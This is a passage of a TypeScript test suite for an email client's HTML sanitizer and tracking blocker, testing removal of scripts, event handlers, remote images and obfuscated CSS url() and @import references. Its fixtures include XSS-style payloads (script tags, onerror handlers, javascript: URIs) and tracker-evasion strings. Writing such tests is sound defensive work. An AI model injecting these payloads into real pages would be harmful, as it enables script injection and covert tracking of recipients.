import { describe, it, expect } from 'vitest';
import DOMPurify from 'dompurify';
import {
  sanitizeEmailHtml,
  sanitizeSignatureHtml,
  sanitizeSignatureHtmlForDisplay,
  sanitizePlainTextRenderedHtml,
  EMAIL_SANITIZE_CONFIG,
  EMAIL_IFRAME_SANITIZE_CONFIG,
  sanitizeI18nHtml,
  sanitizePluginBodyHtml,
  sanitizeEmailHtmlForIframe,
  sanitizeEmailBodyForIframe,
} from '../email-sanitization';
import { restrictDataUriResourcesOnNode } from '../email-data-uri-guard';
import {
  isHttpLinkHref,
  isOpenableLinkHref,
  applyNewTabToAnchor,
} from '../email-links';
import {
  isExternalResourceUrl,
  styleHasExternalUrl,
  stripExternalCssUrls,
  stripExternalStyleSheetCss,
  styleElementText,
  blockExternalResourcesOnNode,
  TRANSPARENT_BLOCKED_PIXEL,
  isAppOriginResourceUrl,
} from '../email-external-resources';
import {
  parseHtmlSafely,
  plainTextToSafeHtml,
} from '../email-text';

describe('email-sanitization', () => {
  describe('sanitizeEmailHtml', () => {
    it('should remove script tags', () => {
      const malicious = '<p>Hello</p><script>alert("XSS")</script>';
      const clean = sanitizeEmailHtml(malicious);
      expect(clean).not.toContain('<script>');
      expect(clean).toContain('Hello');
    });

    it('should remove event handlers', () => {
      const malicious = '<img src="x" onerror="alert(\'XSS\')">';
      const clean = sanitizeEmailHtml(malicious);
      expect(clean).not.toContain('onerror');
    });

    it('should remove iframe, object, embed tags', () => {
      const malicious = '<div>Content</div><iframe src="evil.com"></iframe><object></object>';
      const clean = sanitizeEmailHtml(malicious);
      expect(clean).not.toContain('<iframe');
      expect(clean).not.toContain('<object');
      expect(clean).toContain('Content');
    });

    it('should remove meta, link, base tags', () => {
      const malicious = '<p>Text</p><meta charset="utf-8"><link rel="stylesheet" href="evil.css">';
      const clean = sanitizeEmailHtml(malicious);
      expect(clean).not.toContain('<meta');
      expect(clean).not.toContain('<link');
      expect(clean).toContain('Text');
    });

    it('should preserve safe HTML structure', () => {
      const safe = '<p>Paragraph</p><div><span>Nested</span></div><table><tr><td>Cell</td></tr></table>';
      const clean = sanitizeEmailHtml(safe);
      expect(clean).toContain('<p>');
      expect(clean).toContain('<div>');
      expect(clean).toContain('<table>');
      expect(clean).toContain('Cell');
    });

    it('should preserve safe attributes', () => {
      const withAttrs = '<p style="color: red;" class="text">Styled</p>';
      const clean = sanitizeEmailHtml(withAttrs);
      expect(clean).toContain('style');
      expect(clean).toContain('class');
    });

    it('should handle empty input', () => {
      expect(sanitizeEmailHtml('')).toBe('');
      expect(sanitizeEmailHtml('   ')).toBeTruthy();
    });

    it('should handle malformed HTML', () => {
      const malformed = '<p>Unclosed<div>Tags';
      const clean = sanitizeEmailHtml(malformed);
      expect(clean).toContain('Unclosed');
      expect(clean).toContain('Tags');
    });
  });

  describe('sanitizeSignatureHtml', () => {
    it('should allow basic formatting tags', () => {
      const signature = '<p><strong>John Doe</strong><br><em>Software Engineer</em></p>';
      const clean = sanitizeSignatureHtml(signature);
      expect(clean).toContain('<strong>');
      expect(clean).toContain('<em>');
      expect(clean).toContain('John Doe');
    });

    it('should allow img with https src', () => {
      const signature = '<p>John</p><img src="https://cdn.example.com/logo.png" alt="Logo" width="120" height="40">';
      const clean = sanitizeSignatureHtml(signature);
      expect(clean).toContain('<img');
      expect(clean).toContain('src="https://cdn.example.com/logo.png"');
      expect(clean).toContain('alt="Logo"');
      expect(clean).toContain('width="120"');
      expect(clean).toContain('height="40"');
    });

    it('should allow img with data:image/png;base64 src', () => {
      const dataUri = 'data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABAQMAAAAl21bKAAAAA1BMVEX/AAAZ4gk3AAAAAXRSTlPM0jRW/QAAAAlwSFlzAAALEwAACxMBAJqcGAAAAA1JREFUCNdjYGBgAAAABAABc7Rs9wAAAABJRU5ErkJggg==';
      const signature = `<img src="${dataUri}" alt="Logo">`;
      const clean = sanitizeSignatureHtml(signature);
      expect(clean).toContain('<img');
      expect(clean).toContain('data:image/png;base64,');
    });

    it('should allow img with data:image/jpeg, gif, webp', () => {
      const cases = ['data:image/jpeg;base64,AAA', 'data:image/jpg;base64,AAA', 'data:image/gif;base64,AAA', 'data:image/webp;base64,AAA'];
      for (const src of cases) {
        const clean = sanitizeSignatureHtml(`<img src="${src}" alt="x">`);
        expect(clean).toContain('<img');
        expect(clean).toContain(src);
      }
    });

    it('should strip img with http: src (https only)', () => {
      const signature = '<img src="http://insecure.example.com/logo.png" alt="Logo">';
      const clean = sanitizeSignatureHtml(signature);
      expect(clean).not.toContain('http://insecure.example.com');
      expect(clean).not.toContain('<img');
    });

    it('should strip img with javascript: src', () => {
      const signature = '<img src="javascript:alert(1)" alt="x">';
      const clean = sanitizeSignatureHtml(signature);
      expect(clean).not.toContain('javascript:');
      expect(clean).not.toContain('<img');
    });

    it('should strip img with data:image/svg+xml src (SVG forbidden)', () => {
      const signature = '<img src="data:image/svg+xml;base64,PHN2Zy8+" alt="x">';
      const clean = sanitizeSignatureHtml(signature);
      expect(clean).not.toContain('data:image/svg');
      expect(clean).not.toContain('<img');
    });

    it('should strip img with non-image data: URI', () => {
      const signature = '<img src="data:text/html;base64,PHA+aGk8L3A+" alt="x">';
      const clean = sanitizeSignatureHtml(signature);
      expect(clean).not.toContain('data:text/html');
      expect(clean).not.toContain('<img');
    });

    it('should strip event handlers on img', () => {
      const signature = '<img src="https://cdn.example.com/logo.png" alt="x" onerror="alert(1)" onload="alert(2)">';
      const clean = sanitizeSignatureHtml(signature);
      expect(clean).not.toContain('onerror');
      expect(clean).not.toContain('onload');
      expect(clean).toContain('https://cdn.example.com/logo.png');
    });

    it('should remove video and audio tags', () => {
      const signature = '<p>John</p><video src="vid.mp4"></video><audio src="sound.mp3"></audio>';
      const clean = sanitizeSignatureHtml(signature);
      expect(clean).not.toContain('<video');
      expect(clean).not.toContain('<audio');
    });

    it('should preserve links with safe attributes', () => {
      const signature = '<p><a href="https://example.com" style="color: blue;">Website</a></p>';
      const clean = sanitizeSignatureHtml(signature);
      expect(clean).toContain('<a');
      expect(clean).toContain('href');
      expect(clean).toContain('example.com');
    });

    it('should remove script tags', () => {
      const malicious = '<p>Signature</p><script>alert("XSS")</script>';
      const clean = sanitizeSignatureHtml(malicious);
      expect(clean).not.toContain('<script>');
      expect(clean).toContain('Signature');
    });

    it('should handle empty signatures', () => {
      expect(sanitizeSignatureHtml('')).toBe('');
      expect(sanitizeSignatureHtml('   ')).toBe('');
    });

    it('should be stricter than email sanitization for script-bearing tags', () => {
      const html = '<p>Text</p><table><tr><td>Data</td></tr></table><video src="v.mp4"></video><iframe src="x"></iframe>';
      const emailClean = sanitizeEmailHtml(html);
      const signatureClean = sanitizeSignatureHtml(html);

      // Both preserve tables (signatures are universally table-based)
      expect(emailClean).toContain('<table>');
      expect(signatureClean).toContain('<table');
      expect(signatureClean).toContain('Data');

      // Signature still blocks media and frames
      expect(signatureClean).not.toContain('<video');
      expect(signatureClean).not.toContain('<iframe');
      expect(signatureClean).toContain('Text');
    });

    it('should preserve table layout attributes used by email signatures', () => {
      const signature = '<table cellpadding="0" cellspacing="0" border="0"><tr><td valign="top" align="left" bgcolor="#fafafa" colspan="2">Name</td></tr></table>';
      const clean = sanitizeSignatureHtml(signature);
      expect(clean).toContain('cellpadding');
      expect(clean).toContain('cellspacing');
      expect(clean).toContain('valign');
      expect(clean).toContain('align');
      expect(clean).toContain('bgcolor');
      expect(clean).toContain('colspan');
    });
  });

  describe('parseHtmlSafely', () => {
    it('should return a valid Document', () => {
      const html = '<p>Test</p>';
      const doc = parseHtmlSafely(html);
      expect(doc).toBeInstanceOf(Document);
    });

    it('should not execute scripts', () => {
      let executed = false;
      const html = '<script>executed = true;</script>';
      parseHtmlSafely(html);
      expect(executed).toBe(false);
    });

    it('should handle malformed HTML gracefully', () => {
      const malformed = '<p>Unclosed<div>Tags';
      const doc = parseHtmlSafely(malformed);
      expect(doc).toBeInstanceOf(Document);
      expect(doc.body.textContent).toContain('Unclosed');
    });
  });

  describe('inline CID image handling', () => {
    it('should preserve blob: URLs for CID-replaced images (not treated as external)', () => {
      // Simulate what the component does: replace cid: with blob: object URLs
      const html = '<p>See image:</p><img src="blob:http://localhost/abc-123">';
      const clean = sanitizeEmailHtml(html);
      expect(clean).toContain('blob:');
    });

    it('should preserve data: URLs for CID placeholder images', () => {
      const html = '<img src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7">';
      const clean = sanitizeEmailHtml(html);
      expect(clean).toContain('data:image/gif');
    });

    it('should not leave raw JMAP download URLs after CID replacement pattern', () => {
      // This tests the regex pattern used for CID replacement
      const htmlWithCid = '<img src="cid:image001@example.com">';
      // Simulate the component's replacement: all cid: refs should become blob: or data: URLs
      const replaced = htmlWithCid.replace(
        /\bcid:([^"'\s)]+)/gi,
        () => 'blob:http://localhost/safe-object-url'
      );
      expect(replaced).not.toContain('cid:');
      expect(replaced).toContain('blob:');
    });

    it('should block external http(s) images but not blob/data URLs via DOMPurify hook', () => {
      const html = `
        <img src="blob:http://localhost/inline-ok">
        <img src="https://tracker.evil.com/pixel.png">
        <img src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7">
      `;

      const config = { ...EMAIL_SANITIZE_CONFIG };

      DOMPurify.addHook('afterSanitizeAttributes', (node) => {
        if (node.tagName === 'IMG') {
          const src = node.getAttribute('src');
          if (src && (src.startsWith('http://') || src.startsWith('https://') || src.startsWith('//'))) {
            node.setAttribute('data-blocked-src', src);
            node.removeAttribute('src');
            node.setAttribute('alt', '[Image blocked]');
          }
        }
      });

      const clean = DOMPurify.sanitize(html, config);
      DOMPurify.removeAllHooks();

      // External https image should be blocked
      expect(clean).toContain('data-blocked-src');
      expect(clean).toContain('tracker.evil.com');
      // blob: and data: URLs should NOT be blocked (they don't start with http/https)
      expect(clean).toContain('blob:');
      expect(clean).toContain('data:image/gif');
    });
  });

  describe('isExternalResourceUrl', () => {
    it('detects http(s) and protocol-relative URLs', () => {
      expect(isExternalResourceUrl('https://tracker.example/p.png')).toBe(true);
      expect(isExternalResourceUrl('http://tracker.example/p.png')).toBe(true);
      expect(isExternalResourceUrl('//tracker.example/p.png')).toBe(true);
    });

    it('sees through leading whitespace/newlines (imgNewlineSrc bypass)', () => {
      expect(isExternalResourceUrl('\n\nhttps://tracker.example/p.png')).toBe(true);
      expect(isExternalResourceUrl('  \t https://tracker.example/p.png')).toBe(true);
      // Tab/newline removed anywhere in the URL by the parser.
      expect(isExternalResourceUrl('h\nttps://tracker.example/p.png')).toBe(true);
      expect(isExternalResourceUrl('ht\ttps://tracker.example/p.png')).toBe(true);
    });

    it('treats inline/local schemes as not external', () => {
      expect(isExternalResourceUrl('data:image/png;base64,AAAA')).toBe(false);
      expect(isExternalResourceUrl('blob:http://localhost/abc')).toBe(false);
      expect(isExternalResourceUrl('cid:image001@example.com')).toBe(false);
      expect(isExternalResourceUrl('/relative/path.png')).toBe(false);
      expect(isExternalResourceUrl('')).toBe(false);
      expect(isExternalResourceUrl(null)).toBe(false);
      expect(isExternalResourceUrl(undefined)).toBe(false);
    });
  });

  describe('isHttpLinkHref (open-in-new-tab eligibility)', () => {
    it('treats http(s) and protocol-relative links as new-tab links', () => {
      expect(isHttpLinkHref('https://example.com/page')).toBe(true);
      expect(isHttpLinkHref('http://example.com/page')).toBe(true);
      expect(isHttpLinkHref('//example.com/page')).toBe(true);
      expect(isHttpLinkHref('HTTPS://EXAMPLE.COM')).toBe(true);
    });

    it('sees through obfuscated schemes (leading/embedded whitespace)', () => {
      expect(isHttpLinkHref('\n\nhttps://example.com')).toBe(true);
      expect(isHttpLinkHref('  \t https://example.com')).toBe(true);
      expect(isHttpLinkHref('h\nttps://example.com')).toBe(true);
    });

    it('excludes mailto and other non-web schemes (must NOT open a new tab)', () => {
      expect(isHttpLinkHref('mailto:someone@example.com')).toBe(false);
      expect(isHttpLinkHref('mailto:someone@example.com?subject=Hi')).toBe(false);
      expect(isHttpLinkHref('tel:+15551234567')).toBe(false);
      expect(isHttpLinkHref('sms:+15551234567')).toBe(false);
      expect(isHttpLinkHref('cid:image001@example.com')).toBe(false);
      expect(isHttpLinkHref('#section')).toBe(false);
      expect(isHttpLinkHref('/relative/path')).toBe(false);
      expect(isHttpLinkHref('')).toBe(false);
      expect(isHttpLinkHref(null)).toBe(false);
      expect(isHttpLinkHref(undefined)).toBe(false);
    });
  });

  describe('applyNewTabToAnchor', () => {
    const anchor = (html: string): HTMLAnchorElement =>
      parseHtmlSafely(html).querySelector('a')!;

    it('adds target/rel to http(s) links', () => {
      const a = anchor('<a href="https://example.com">x</a>');
      applyNewTabToAnchor(a);
      expect(a.getAttribute('target')).toBe('_blank');
      expect(a.getAttribute('rel')).toBe('noopener noreferrer');
    });

    it('strips target/rel from mailto links', () => {
      const a = anchor('<a href="mailto:a@b.com" target="_blank" rel="noopener noreferrer">x</a>');
      applyNewTabToAnchor(a);
      expect(a.getAttribute('target')).toBeNull();
      expect(a.getAttribute('rel')).toBeNull();
    });

    it('strips target from tel: and in-page #anchors', () => {
      const tel = anchor('<a href="tel:+1555" target="_blank">x</a>');
      applyNewTabToAnchor(tel);
      expect(tel.getAttribute('target')).toBeNull();
      const frag = anchor('<a href="#section" target="_blank">x</a>');
      applyNewTabToAnchor(frag);
      expect(frag.getAttribute('target')).toBeNull();
    });

    it('ignores non-anchor elements', () => {
      const span = parseHtmlSafely('<span target="_blank">x</span>').querySelector('span')!;
      applyNewTabToAnchor(span);
      expect(span.getAttribute('target')).toBe('_blank');
    });
  });

  describe('sanitizeI18nHtml', () => {
    it('preserves an authored target="_blank" and hardens rel (regression: DOMPurify strips target)', () => {
      const out = sanitizeI18nHtml(
        'See the <a href="https://bulwarkmail.org/docs/guides/account-security" class="underline" target="_blank">documentation</a>.',
      );
      expect(out).toContain('target="_blank"');
      expect(out).toContain('rel="noopener noreferrer"');
      expect(out).toContain('href="https://bulwarkmail.org/docs/guides/account-security"');
    });

    it('leaves links without a target untouched (no spurious new tab)', () => {
      const out = sanitizeI18nHtml('Go <a href="/settings">here</a>.');
      expect(out).toContain('href="/settings"');
      expect(out).not.toContain('target=');
    });
  });

  describe('styleHasExternalUrl / stripExternalCssUrls', () => {
    it('detects and strips plain external url()', () => {
      const style = 'background:url(https://tracker.example/p.png)';
      expect(styleHasExternalUrl(style)).toBe(true);
      expect(stripExternalCssUrls(style)).toBe('background:url()');
    });

    it('detects and strips CSS-escaped external url()', () => {
      const style = 'background:url(\\68ttps://tracker.example/p.png)';
      expect(styleHasExternalUrl(style)).toBe(true);
      expect(stripExternalCssUrls(style)).toBe('background:url()');
    });

    it('detects url() with whitespace/quotes', () => {
      expect(styleHasExternalUrl("background: url( '\n https://t/p.png' )")).toBe(true);
    });

    it('leaves data: and relative url() untouched', () => {
      const style = "background:url('data:image/png;base64,AAAA')";
      expect(styleHasExternalUrl(style)).toBe(false);
      expect(stripExternalCssUrls(style)).toBe(style);
    });

    const BS = String.fromCharCode(92);

    it('detects an escaped url keyword', () => {
      const style = `background:${BS}75 rl(https://tracker.example/p.png)`;
      expect(styleHasExternalUrl(style)).toBe(true);
      expect(stripExternalCssUrls(style)).not.toContain('tracker.example');
    });

    it('detects image-set() with plain strings', () => {
      const style = "background-image:image-set('https://tracker.example/p.png' 1x)";
      expect(styleHasExternalUrl(style)).toBe(true);
      expect(stripExternalCssUrls(style)).toBe('background-image:none');
    });

    it('detects an unclosed url() at the end of the declarations', () => {
      const style = 'width:9px;background:url(https://tracker.example/p.png';
      expect(styleHasExternalUrl(style)).toBe(true);
      expect(stripExternalCssUrls(style)).not.toContain('tracker.example');
    });

    it('detects backslash-spelled hosts inside url()', () => {
      // CSS reads an escaped backslash as one "\", which the URL parser
      // then treats as "/": "/\host" is "//host".
      expect(styleHasExternalUrl(`background:url(/${BS}${BS}tracker.example/p.png)`)).toBe(true);
    });
  });

  describe('isExternalResourceUrl: backslashes and slashless schemes', () => {
    const BS = String.fromCharCode(92);
    it.each([
      `https:/${BS}tracker.example/p.gif`,
      `https:${BS}${BS}tracker.example/p.gif`,
      `/${BS}tracker.example/p.gif`,
      `${BS}${BS}tracker.example/p.gif`,
      'https:tracker.example/p.gif',
    ])('treats %s as external', (url) => {
      expect(isExternalResourceUrl(url)).toBe(true);
    });

    it('still leaves a plain relative path alone', () => {
      expect(isExternalResourceUrl('/relative/path.png')).toBe(false);
    });
  });

  describe('stripExternalStyleSheetCss (<style> block defence-in-depth, #457)', () => {
    it('strips external url() inside a style rule', () => {
      expect(stripExternalStyleSheetCss("#x{background:url('http://tracker.example/y')}"))
        .toBe('#x{background:url()}');
    });

    it('strips the CSS-escaped url() keyword (\\75\\72\\6C()', () => {
      expect(stripExternalStyleSheetCss("#x{background:\\75\\72\\6C('http://tracker.example/y')}"))
        .toBe('#x{background:url()}');
    });

    it('removes a remote @import (bare-string form)', () => {
      expect(stripExternalStyleSheetCss('@import "http://tracker.example/s.css";\n#x{color:red}'))
        .toBe(' \n#x{color:red}');
      expect(stripExternalStyleSheetCss("@import '//tracker.example/s.css';")).toBe(' ');
    });

    it('cuts out an @import only where a statement starts, and elsewhere empties its address', () => {
      // Cutting it out of another rule's prelude would join `/` and `*`
      // into a comment opener.
      expect(stripExternalStyleSheetCss('.z{} /@import "https://t.example/y.css";* "*/ .a{color:red} "'))
        .toBe('.z{} /@import "";* "*/ .a{color:red} "');
      // Cut out of another at-rule's prelude, it would hand that one the string after it.
      expect(stripExternalStyleSheetCss('@import @import "https://t.example/y.css"; "/api/x.css";'))
        .toBe('@import @import ""; "/api/x.css";');
      expect(stripExternalStyleSheetCss('.a{} @import "https://t.example/y.css"; .b{}')).toBe('.a{}   .b{}');
    });

    it('never joins what stands around a replacement into a new token', () => {
      // `none` doesn't run on into the name after the function it replaces.
      expect(stripExternalCssUrls('background:image-set("https://t.example/a.png" 1x)x'))
        .toBe('background:none x');
      expect(stripExternalCssUrls('background:image-set("https://t.example/a.png" 1x)(a)'))
        .toBe('background:none (a)');
    });

    it('writes only a `</` of a sheet as an escape, which reads as the same character', () => {
      expect(styleElementText('a<b </style><!-- \\</x \\\\</y')).toBe('a<b \\3c /style><!-- \\3c /x \\\\\\3c /y');
      // A `<` before an escape stays a delimiter: `\3c ` would run on into it.
      expect(styleElementText('x:<\\75rl(a"b)')).toBe('x:<\\75rl(a"b)');
    });

    it('ends an @import statement with the block that follows it', () => {
      expect(stripExternalStyleSheetCss('@import "https://t.example/a.css" {color:red} .a{color:blue}'))
        .toBe('  .a{color:blue}');
    });

    it('empties the address of an @import that stands inside another statement', () => {
      // The browser ends @layer and @charset at the first `;`, open bracket or not.
      expect(stripExternalStyleSheetCss('@layer x(; @import "https://t.example/a.css";'))
        .toBe('@layer x(; @import "";');
      expect(stripExternalStyleSheetCss('@charset "x" ( ]; @import url(https://t.example/a.css);'))
        .toBe('@charset "x" ( ]; @import url();');
    });

    it('takes out an image function whose address is put together when the style is applied', () => {
      expect(stripExternalCssUrls('--s:"https://t.example/a.png";background-image:image-set(var(--s) 1x)'))
        .toBe('--s:"https://t.example/a.png";background-image:none');
      expect(stripExternalCssUrls('background-image:-webkit-image-set(env(--s))')).toBe('background-image:none');
      expect(stripExternalStyleSheetCss('.a{background:image(attr(data-x))} .b{src:src(var(--s))}'))
        .toBe('.a{background:none} .b{src:url()}');
      expect(styleHasExternalUrl('background-image:image-set(var(--s) 1x)')).toBe(true);
    });

    it('takes out an image function holding anything its grammar has no place for', () => {
      for (const inner of [
        'if(media(all): "/api/x"; else: "/api/x")', 'if(supports(display:block): "/api/x")', 'if(style(--c:1): "/api/x")',
        '--f()', '--f("/api/x")', 'inherit(--s)', 'foo("/api/x")', '(a)', '[a]', 'unknownword', 'light-dark("/a", "/b")',
        // Taken as an image function or a colour, these would let their string or url() through.
        'if("/api/x")', 'light-dark(url(/a), url(/b))',
        'linear-gradient(var(--c), red)', 'type(--t())',
      ]) {
        expect(stripExternalCssUrls(`background-image:image-set(${inner} 1x)`), inner).toBe('background-image:none');
      }
      expect(stripExternalStyleSheetCss('@function --f() { result: "/api/x"; } .a{background-image:image-set(--f() 1x)}'))
        .toBe('@function --f() { result: "/api/x"; } .a{background-image:none}');
    });

    it('keeps gradients, colours, calc() resolutions and type() inside an image function', () => {
      for (const style of [
        'background-image:image-set(linear-gradient(to right, #fff 0%, rgb(0 0 0 / 50%) 100%) 1x, "cid:a" calc(1x + 1x))',
        'background-image:-webkit-image-set(url(cid:a) 1x, url(cid:b) 2x)',
        'background-image:cross-fade(radial-gradient(circle at center, red, transparent) 30%, url(cid:a))',
        'background-image:image-set("cid:a.avif" type("image/avif") 1x, "cid:a.jpg" type("image/jpeg") 1x)',
        'background-image:image(ltr "cid:a", oklch(0.7 0.1 200))',
        'background:-webkit-gradient(linear, left top, left bottom, from(#fff), to(#000), color-stop(0.5, red))',
        // System colours, every predefined colour space, contrast-color() and light-dark() with colours.
        'background-image:image-set(linear-gradient(Canvas, CanvasText, ButtonFace, AccentColor, -webkit-link) 1x)',
        'background-image:image-set(linear-gradient(color(display-p3-linear 1 0 0), contrast-color(red), light-dark(white, black)) 1x)',
      ]) {
        expect(stripExternalCssUrls(style), style).toBe(style);
        expect(styleHasExternalUrl(style), style).toBe(false);
      }
    });

    it('keeps a url() with known modifiers and takes out one with anything else after its string', () => {
      expect(stripExternalStyleSheetCss('.a{background:url("cid:a" crossorigin(anonymous) integrity("sha384-x"))}'))
        .toBe('.a{background:url("cid:a" crossorigin(anonymous) integrity("sha384-x"))}');
      // referrerpolicy(unsafe-url) would hand a remote host the page's address.
      expect(stripExternalStyleSheetCss('.a{background:url("cid:a" referrerpolicy(no-referrer))}')).toBe('.a{background:url()}');
      expect(stripExternalStyleSheetCss('.a{background:url("cid:a" var(--x))}')).toBe('.a{background:url()}');
      expect(stripExternalStyleSheetCss('.a{background:url("cid:a" "/api/x")}')).toBe('.a{background:url()}');
    });

    it('takes out a src() without a string, and judges one with a string as a url()', () => {
      expect(stripExternalStyleSheetCss('.a{background:src(cid-a)}')).toBe('.a{background:url()}');
      expect(stripExternalStyleSheetCss('.a{background:src("https://t.example/a.png")}')).toBe('.a{background:url()}');
      expect(stripExternalStyleSheetCss('.a{background:src("cid:a")}')).toBe('.a{background:src("cid:a")}');
    });

    it('drops an @import whose prelude holds more than supports() and a media query', () => {
      const kept = '@import "cid:a" supports(display:grid) screen and (min-width: 600px), print;';
      expect(stripExternalStyleSheetCss(kept)).toBe(kept);
      // An import into a layer could put its rules into the frame's policy layer.
      for (const prelude of ['foo(x)', '"b"', '#x', 'url(cid:b)', '@x', 'layer(bulwark-policy)', 'layer', 'LAYER(a.b)', 'supports(a;b)']) {
        expect(stripExternalStyleSheetCss(`@import "cid:a" ${prelude}; .a{color:red}`), prelude).toBe('  .a{color:red}');
      }
      // A block ends the at-rule.
      expect(stripExternalStyleSheetCss('@import "cid:a" {} .a{color:red}')).toBe('  .a{color:red}');
    });

    it('neutralises a remote @import url() form', () => {
      expect(stripExternalStyleSheetCss('@import url(http://tracker.example/s.css);'))
        .toBe('@import url();');
    });

    it('leaves a stylesheet with no external refs unchanged (escapes intact)', () => {
      const css = '#x{content:"\\2014";background:url(data:image/png;base64,AAAA)}';
      expect(stripExternalStyleSheetCss(css)).toBe(css);
    });

    it('blockExternalResourcesOnNode strips a <style> block and reports blocked', () => {
      const style = parseHtmlSafely(
        '<body><style>#x{background:url(http://tracker.example/y)}</style></body>',
      ).body.firstElementChild!;
      expect(blockExternalResourcesOnNode(style)).toBe(true);
      expect(style.textContent).toBe('#x{background:url()}');
    });
  });

  describe('blockExternalResourcesOnNode (anti-tracking vectors)', () => {
    function el(html: string): Element {
      return parseHtmlSafely(`<body>${html}</body>`).body.firstElementChild!;
    }

    it('blocks an img whose src is hidden behind a leading newline', () => {
      const img = el('<img src="">');
      img.setAttribute('src', '\n\nhttps://tracker.example/pixel.png');
      expect(blockExternalResourcesOnNode(img)).toBe(true);
      expect(img.getAttribute('data-blocked-src')).toBe('https://tracker.example/pixel.png');
      expect(img.getAttribute('src')).toBe(TRANSPARENT_BLOCKED_PIXEL);
    });

    it('blocks img srcset', () => {
      const img = el('<img srcset="https://tracker.example/1x.png 1x, https://tracker.example/2x.png 2x">');
      expect(blockExternalResourcesOnNode(img)).toBe(true);
      expect(img.hasAttribute('srcset')).toBe(false);
      expect(img.getAttribute('data-blocked-srcset')).toContain('tracker.example');
    });

    it('blocks <picture><source srcset> (pictureSource)', () => {
      const source = el('<source srcset="https://tracker.example/pic.webp" type="image/webp">');
      expect(blockExternalResourcesOnNode(source)).toBe(true);
      expect(source.hasAttribute('srcset')).toBe(false);
    });

    it('blocks <source src> for media', () => {
      const source = el('<source src="https://tracker.example/v.mp4">');
      expect(blockExternalResourcesOnNode(source)).toBe(true);
      expect(source.hasAttribute('src')).toBe(false);
      expect(source.getAttribute('data-blocked-src')).toContain('tracker.example');
    });

    it('blocks <video poster> (videoPoster)', () => {
      const video = el('<video poster="https://tracker.example/poster.jpg"></video>');
      expect(blockExternalResourcesOnNode(video)).toBe(true);
      expect(video.hasAttribute('poster')).toBe(false);
      expect(video.getAttribute('data-blocked-poster')).toContain('tracker.example');
    });

    it('blocks video src', () => {
      const video = el('<video src="https://tracker.example/v.mp4"></video>');
      expect(blockExternalResourcesOnNode(video)).toBe(true);
      expect(video.hasAttribute('src')).toBe(false);
    });

    it('blocks the legacy background attribute', () => {
      // <td> is foster-parented out of <body>, so build it directly.
      const td = document.createElement('td');
      td.setAttribute('background', 'https://tracker.example/bg.png');
      expect(blockExternalResourcesOnNode(td)).toBe(true);
      expect(td.hasAttribute('background')).toBe(false);
      expect(td.getAttribute('data-blocked-background')).toContain('tracker.example');
    });

    it('strips external inline style url() including CSS escapes (cssEscape)', () => {
      const div = el('<div style="background:url(\\68ttps://tracker.example/p.png)">x</div>');
      expect(blockExternalResourcesOnNode(div)).toBe(true);
      expect(div.getAttribute('style')).not.toContain('tracker.example');
      expect(div.getAttribute('data-blocked-style')).toContain('tracker.example');
    });

    it('does not block inline/local resources', () => {
      const img = el('<img src="blob:http://localhost/inline">');
      expect(blockExternalResourcesOnNode(img)).toBe(false);
      expect(img.getAttribute('src')).toBe('blob:http://localhost/inline');

      const dataImg = el('<img src="data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7">');
      expect(blockExternalResourcesOnNode(dataImg)).toBe(false);

      const cidImg = el('<img src="cid:logo@example.com">');
      expect(blockExternalResourcesOnNode(cidImg)).toBe(false);
    });

    it('works as a DOMPurify afterSanitizeAttributes hook across all vectors', () => {
      const html = `
        <img src="&#10;&#10;https://tracker.example/a.png">
        <picture><source srcset="https://tracker.example/b.webp"><img src="https://tracker.example/c.png"></picture>
        <div style="background:url(\\68ttps://tracker.example/d.png)">bg</div>
      `;
      DOMPurify.addHook('afterSanitizeAttributes', (node) => {
        blockExternalResourcesOnNode(node as Element);
      });
      const clean = DOMPurify.sanitize(html, EMAIL_SANITIZE_CONFIG);
      DOMPurify.removeAllHooks();

      const doc = parseHtmlSafely(clean);
      // No live src/srcset/style references the tracker anymore.
      doc.querySelectorAll('img, source').forEach((node) => {
        expect(node.getAttribute('src') ?? '').not.toContain('tracker.example');
        expect(node.getAttribute('srcset') ?? '').not.toContain('tracker.example');
      });
      expect(doc.querySelector('div')?.getAttribute('style') ?? '').not.toContain('tracker.example');
      // The originals are stashed for the banner/affordance.
      expect(clean).toContain('data-blocked-src');
      expect(clean).toContain('data-blocked-srcset');
      expect(clean).toContain('data-blocked-style');
    });
  });

  describe('Email Privacy Tester exact payloads (iframe render path)', () => {
    function render(html: string): string {
      DOMPurify.addHook('afterSanitizeAttributes', (node) =>
        blockExternalResourcesOnNode(node as Element)
      );
      const out = DOMPurify.sanitize(html, EMAIL_IFRAME_SANITIZE_CONFIG);
      DOMPurify.removeAllHooks();
      return out;
    }

    it('pictureSource: <picture><source srcset> does not keep a live external ref', () => {
      const source = parseHtmlSafely(render('<picture><source srcset="http://TRACK/"><img src="#"></picture>')).querySelector('source')!;
      expect(source.hasAttribute('srcset')).toBe(false);
      expect(source.getAttribute('data-blocked-srcset')).toContain('TRACK');
    });

    it('imgNewlineSrc: newline after the first slash (protocol-relative) is blocked', () => {
      const img = parseHtmlSafely(render('<img src="/\n/TRACK_HOST/PATH">')).querySelector('img')!;
      expect(img.getAttribute('src')).toBe(TRANSPARENT_BLOCKED_PIXEL);
      expect(img.getAttribute('data-blocked-src')).toContain('TRACK_HOST');
    });

    it('videoPoster: poster and src are both stripped', () => {
      const video = parseHtmlSafely(render('<video poster="http://TRACK/" autoplay="true" src="http://OTHER/"></video>')).querySelector('video')!;
      expect(video.hasAttribute('poster')).toBe(false);
      expect(video.hasAttribute('src')).toBe(false);
      expect(video.getAttribute('data-blocked-poster')).toContain('TRACK');
      expect(video.getAttribute('data-blocked-src')).toContain('OTHER');
    });

    it('anchor href is preserved (links stay clickable; DNS prefetch is disabled via iframe meta)', () => {
      const out = render('<a href="http://TRACK/">link</a>');
      expect(out).toContain('href="http://TRACK/"');
    });
  });

  describe('plainTextToSafeHtml', () => {
    it('escapes HTML-special characters in surrounding text', () => {
      const result = plainTextToSafeHtml('<script>alert(1)</script> & "q" \'q\'');
      expect(result).not.toContain('<script>');
      expect(result).toContain('&lt;script&gt;');
      expect(result).toContain('&amp;');
      expect(result).toContain('&quot;');
      expect(result).toContain('&#39;');
    });

    it('linkifies http(s) URLs', () => {
      const result = plainTextToSafeHtml('visit http://example.com/path now');
      expect(result).toContain('<a href="http://example.com/path"');
